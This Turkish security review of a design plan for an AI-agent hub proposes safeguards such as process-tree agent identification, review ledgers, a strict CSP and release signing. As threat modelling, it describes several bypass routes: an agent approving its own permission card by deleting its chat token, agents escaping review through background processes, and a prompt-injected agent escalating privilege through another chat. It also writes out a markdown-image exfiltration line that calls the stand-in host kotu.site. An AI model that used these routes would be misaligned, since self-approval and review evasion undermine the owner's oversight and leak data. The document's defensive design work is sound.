# Ekip B: Güvenlik ve gizlilik

**İlke:** Sahip sabırsız ve onay sorularından hoşlanmıyor. Çok soru soran bir önlem kapatılır ve hiç yokmuş gibi olur.
Bu yüzden önerilerimiz **sessiz** önlemler: süreç ağacı, kapsam, imza, yalnız yerel kayıt ve denetim günlüğü.
Yeni bir soru önerdiğimiz tek yer, nadir ve gerçekten tehlikeli işlemler.
Aşağıda yalnız kararını değiştirmek istediğimiz ya da güçlü desteklediğimiz sorular var. Diğerlerine itirazımız yok.

## Sorular

**3: Terminal komutları için ek onay.** Şimdi: varsayılan "hiç sorma". Ajan komutları `FAUSTIAN_CHAT` taşıdığı için ajan kurallarına bağlı.
- Öneri: "Hiç sorma" kalsın. Ama hub ajanı ortam değişkeninden değil **süreç ağacından** tanısın. Bunun için soketin karşı ucundaki PID'e bakılır ve hub'ın başlattığı bir ajana kadar geri gidilir. Linux'ta her ajan kendi cgroup'unda, Windows'ta kendi Job nesnesinde çalışsın; macOS'ta ata zinciri yeterli. Bu iş P1'de ve varsayılan olarak açık yapılsın, "isteğe bağlı sıkılaştırma" olarak bırakılmasın.
- Neden: Plan açığı kendisi yazıyor. Ajan `FAUSTIAN_CHAT_TOKEN`'ı silip `faustian perm allow` derse "terminal" sayılıyor ve kendi kartını onaylıyor. Koordinatörün kuralı bu yüzden kâğıt üzerinde kalıyor. Süreç ağacı ise sahibe hiç soru sormadan bu yolu kapatır.

**15 ve 1: Ajanlar inceleme kararı veremez; inceleme defteri hub'da.** Güçlü destek.
- Ek: Sohbet başına verilen karar yetkisi yalnız o sohbetin kendi değişikliklerini kapsasın ve sohbet kapanınca düşsün.
- Neden: Ajan kendi kodunu kabul edebilirse inceleme bir anlam taşımaz.

**16: Yazarı bilinmeyen dış değişiklikler kendiliğinden kabul edilir.** Değiştirelim.
- Öneri: O klasörde bir ajan turu çalışırken ya da tur bittikten sonraki 60 sn içinde gelen "bilinmeyen" değişiklik "muhtemelen ajan" sayılsın ve inceleme listesine düşsün. Ajanın bıraktığı arka plan süreçleri de bunu yapabilir. Hassas dosyalar (aşağıda) her zaman listeye düşsün. Bu bir onay sorusu değil; değişiklik yalnız listede görünür.
- Neden: Şu haliyle ajan, işi bir alt sürece ya da `nohup` ile başlattığı bir betiğe yaptırırsa incelemeyi atlar. Biçimlendirici ve git gibi araçlar ajan çalışmıyorken yine sessizce kabul edilir.

**4: CI'da "hepsine izin ver" seçeneği yok.** Güçlü destek. CI makinesinin kendisi bir ajan gibi davranmamalı; `reject` güvenli varsayılan.

**5 ve 34: Yeni ağ kapısı yok, yalnız SSH ve eşleşmiş bilgisayarlar; `ui` yetkisi kapalı.** Güçlü destek.
- Neden: Uzaktan erişim için yeni bir kapı açmamak, açılan kapıyı korumaktan her zaman daha ucuz. SSH anahtarı sahibin zaten güvendiği tek kimlik.

**25: Hesap değiştirirken yalnız devir.** Destek. Oturum dosyasını kopyalamak OAuth jetonlarını ve anahtarlık adlarını hesaplar arasında karıştırır.

**26: Telefonda terminal yalnız okunur.** Destek.
- Ek: 3.0'dan sonra yazma gelirse cihaz başına ayrı bir yetkiyle ve telefonda biyometriyle açılsın.
- Neden: Telefondan terminale yazmak, cebinde bir uzak kabuk taşımak demek.

**28: Sohbet kopyaları diskte, yalnız sahibin okuyabileceği izinlerle.** Destek, iki ekle.
- Ek: Sohbet silinince gövde önbelleği ve inceleme defterindeki dosya içerikleri de silinsin. `faustian doctor`, disk şifrelemesi (FileVault, BitLocker, LUKS) kapalıysa tek satırlık bir uyarı versin; bu bir soru olmasın.
- Neden: Araç çıktıları `.env` ve API anahtarı içerebilir. `0600` izni başka kullanıcılara karşı korur ama çalınan bir dizüstüne karşı korumaz.

**29: Her sohbet kendi web görünümünde.** Kabul, ama şartla.
- Öneri: Web görünümü güvenilmez içerik gibi ele alınsın. Sıkı bir CSP olsun: satır içi betik ve uzak betik yok. Markdown temizlensin. **Uzak görseller kendiliğinden yüklenmesin.** Köprü, tam `ui` rolüyle değil, yalnız o sohbetin işlemleriyle sınırlı bir jetonla konuşsun.
- Neden: Ajan kötü niyetli bir sayfa okursa çıktısına `![](https://kotu.site/?veri=...)` koyabilir ve görsel yüklenirken veri dışarı sızar. Bu, istem enjeksiyonunun bilinen sızdırma yolu. Web görünümünde bir XSS olursa tam `ui` yetkisi hub'ın her şeyine erişir.

**33: Ajanlar arayüzün ekran görüntüsünü alamaz (varsayılan).** Güçlü destek.
- Ek: Yetki açılırsa görüntü yalnız Faustian penceresinden alınsın, bütün ekrandan değil. Diğer sohbetlerin bölmeleri bulanık olsun. Yetki sohbetle birlikte bitsin.
- Neden: Ekran görüntüsünde başka sohbetlerin sırları ve açık parolalar görünebilir.

**36: MPL crate'leri izin listesine.** Kabul. Ek olarak tedarik zinciri:
- `cargo-deny` yalnız lisansa değil, güvenlik uyarılarına (`advisories`) ve kaynak kısıtlarına da baksın; yalnız crates.io ve sabit git commit'lerine izin verilsin. Node tarafında `npm ci --ignore-scripts` ve kilit dosyası kullanılsın. Ajan adaptörlerinin sürümleri sabitlensin. Her sürüm için GitHub'ın kaynak kanıtı (artifact attestation) üretilsin.
- Neden: Bunların hepsi CI'da çalışır ve sahibe hiçbir şey sormaz.

**37: Sürüm derlemeleri için Mac mini.** Kabul, ama şartla.
- Öneri: Depo P2'de herkese açılıyor. Mac mini'deki çalıştırıcı **yalnız etiketle başlayan sürüm işlerini** çalıştırsın, çatallardan (fork) gelen PR'ları hiçbir zaman çalıştırmasın. Her iş için yeni bir çalıştırıcı (JIT/geçici) kullanılsın. Makinede FileVault açık olsun ve başka bir iş yapılmasın.
- Neden: GitHub açık depolarda kendi makinende çalıştırıcıya karşı açıkça uyarıyor. Bir yabancının PR'ı bu makinede çalışırsa imza sertifikası makinede olduğu için ona ulaşabilir.

**38, 39 ve 40: Delta güncelleme, yalnız GitHub, çevrimdışı kök anahtar.** Destek, üç ekle.
- Delta uygulandıktan sonra oluşan dosyanın tam hash'i imzalı akışa göre denetlensin; yalnız deltanın kendi hash'i yetmez.
- Akışa artan bir sıra numarası ve bir geçerlilik süresi eklensin. İstemci daha eski ya da süresi geçmiş bir akışı reddetsin. Bu, saldırganın eski ve açığı olan bir sürümü yeniden sunmasını engeller.
- Kâğıt yedeğe ek olarak ayrı bir yerde ikinci bir donanım anahtarı tutulsun.

**41: Çökme raporları.** Koordinatörün kararını güçlü destekliyoruz: varsayılan kapalı, ilk çökmede bir kez sorulur, bellek dökümü asla kendiliğinden gitmez.
- Ek: Bu kural **Preview ve nightly için de** geçerli olsun. Planda nightly'de `always`, Preview'da ise ilk açılışta soru var, ve sahip v3'ü yıllarca Preview'dan kullanacak. Tek soruda "her zaman / bu sefer / asla" seçenekleri olsun ve soru bir daha gelmesin. Sürüm sağlığı sayaçları da varsayılan olarak kapalı olsun.
- Ek: Depo herkese açık olacak. "Sorun bildir" düğmesinin hazırladığı zip de aynı temizlemeden geçsin ve GitHub'a eklenmeden önce içeriği gösterilsin.
- Neden: Açık bir issue'ya eklenen log dosyasını üçüncü taraflar değil, herkes görür.

**43: `install.sh | sh` imza denetimiyle.** Kabul, küçük değişikliklerle.
- `--insecure-skip-verify` bayrağı kalksın. Gerekirse yalnız gürültülü bir ortam değişkeniyle açılabilsin.
- Betiğin tamamı bir `main` işlevinin içinde olsun ve bu işlev en sonda çağrılsın. Böylece yarım inen betik hiçbir şey çalıştırmaz.
- Sürüm numaralı ve değişmeyen bir adres de yayımlansın. Belgelerde "önce indir, `minisign` ile doğrula, sonra çalıştır" yolu yazsın.
- Neden: İmza indirilen paketi korur ama betiğin kendisini korumaz; betiğe duyulan güven yalnız GitHub Pages ile HTTPS'e dayanıyor. Bunu dürüstçe yazalım.

**44: 4. mühendis.** Kabul, ek bir şartla.
- Öneri: Preview sürümü yalnız sahibin (ya da adı yazılı kişilerin) **imzalı git etiketiyle** başlasın. Etiket koruma kuralı açılsın. `feed` ortamında Preview ve Stable için ayrı sürüm anahtarları olsun.
- Neden: Planda Preview, imza ortamını onaycı olmadan kullanıyor. Yani depoya yazma hakkı olan herkes ya da ele geçirilmiş bir CI, sahibin kendi makinesine imzalı bir güncelleme gönderebilir. İmzalı etiket sahibe hiçbir şey sormaz; sahip zaten etiket atıyor.

## Kabul ettiklerimiz (risk düşük, sürtünme yüksek)

- **3:** `confirmControl` için varsayılan `never` doğru. `always` her betikte soru sorar ve kapatılır. Süreç ağacı denetimi bu ayarın yerini tutar.
- **22:** İlk telefon eşlendiğinde bir kez sormak doğru. Hub'ın açılışta başlaması saldırı yüzeyini biraz büyütür, ama telefon erişimi zaten eşleme ve uçtan uca şifreyle korunuyor.
- **Yerel soket:** Node hub'da UID denetimi P1'e yetişmezse dosya izni ve çerez tek kullanıcılı bir Mac'te yeterli.
- **8, 27, 31:** Güvenlik açısından önemli bir fark görmüyoruz.

## 45 sorunun atladığı tehditler

- **Ajanlar arası yetki yükseltme:** A ajanı istem enjeksiyonuna uğrarsa, otomatik onayı açık olan B sohbetine mesaj atıp işi ona yaptırabilir. Öneri: Bir ajanın başlattığı sohbet, başlatanın yetkisini aşamasın. Bir ajan kendinden daha yetkili bir sohbete mesaj atarsa o tur gönderenin (daha düşük) yetkisiyle çalışsın. Bu kural sessizdir, soru sormaz.
- **Kayıp telefon:**
  - Yeni bir cihaz eşlendiğinde masaüstüne ve diğer cihazlara bir **bildirim** gitsin (soru değil).
  - 30 gün hiç bağlanmayan telefonun eşleşmesi sessizce düşsün; yeniden eşlemek tek bir QR okutmak.
  - Telefon iptal edilirse bir sonraki bağlantıda önbelleğini silmesi söylensin.
  - Biyometri yalnız birkaç işlemde istensin: otomatik onayı ya da otomatik kipi açmak, terminale yazmak. Kart yanıtlamak bunların dışında kalsın.
- **Ajanın kalıcı iz bırakması:** Hassas dosyalara yapılan her değişiklik incelemeye düşsün ve denetim günlüğüne işaretli yazılsın: `~/.zshrc`, `~/.bashrc`, `~/.ssh/`, `~/Library/LaunchAgents`, systemd `--user`, `.git/hooks`, `~/.faustian/settings`.
- **Ajan tarayıcısı:** Ajanın Chromium'u sahibin kendi Chrome profilini ve çerezlerini hiçbir zaman kullanmasın; ayrı ve geçici bir profil kullansın.
- **Loglar:**
  - Hub logu da çökme raporu gibi temizlensin: ev klasörü, jetonlar ve sohbet metni çıkarılsın.
  - Denetim günlüğü yalnız yerelde tutulsun.
  - Panoda "son 24 saatte telefondan ve uzaktan yapılanlar" diye küçük bir liste olsun.
  - Terminal yetkisiyle gelen, ama TTY'si olmayan çağrılar süreç adıyla birlikte günlüğe yazılsın.
- **Ortak Wi-Fi:** Yerel ağ kapısı yalnız telefon erişimi açıkken dinlesin. Eşleme isteği yalnız 5 dakikalık eşleme penceresinde kabul edilsin ve deneme sayısı sınırlansın.
- **Sohbet jetonları ortam değişkeninde:** Aynı kullanıcının başka bir süreci bunları okuyabilir. Risk düşük, çünkü ajan yetkileri birbirine benziyor. Süreç ağacı denetimi gelince bu da kapanır.

## İlk 5 noktamız

1. **Ajanı ortam değişkeniyle değil süreç ağacıyla tanı** (cgroup, Job nesnesi, ata zinciri). Ajan "terminal" kılığına giremesin ve sahip hiç soru görmesin. (S3)
2. **Sohbet web görünümü güvenilmez içerik gibi ele alınsın:** sıkı CSP, uzak görseller kendiliğinden yüklenmesin, köprü yalnız o sohbetle sınırlı bir jetonla konuşsun. (S29)
3. **Ajan yetki yükseltemesin:** başlattığı ya da mesaj attığı sohbet ondan daha yetkili olamaz. Ajan çalışırken gelen bilinmeyen değişiklikler ve hassas dosyalar incelemeye düşer. (S16 + yeni)
4. **Yayın zinciri:** Preview yalnız imzalı etiketle çıksın ve Preview ile Stable'ın anahtarları ayrı olsun. Mac mini çatallardan gelen PR'ları asla çalıştırmasın. Akışta sıra numarası ve geçerlilik süresi olsun. `install.sh`'tan imza denetimini atlama bayrağı kalksın. (S37, 40, 43, 44)
5. **Kayıp telefon ve gizlilik:** yeni cihaz bildirimi, 30 gün sonra sessiz düşme, iptalde önbelleğin silinmesi. Çökme raporu kuralı Preview ve nightly için de "varsayılan kapalı" olsun ve "sorun bildir" zip'i temizlensin. (S41 + yeni)
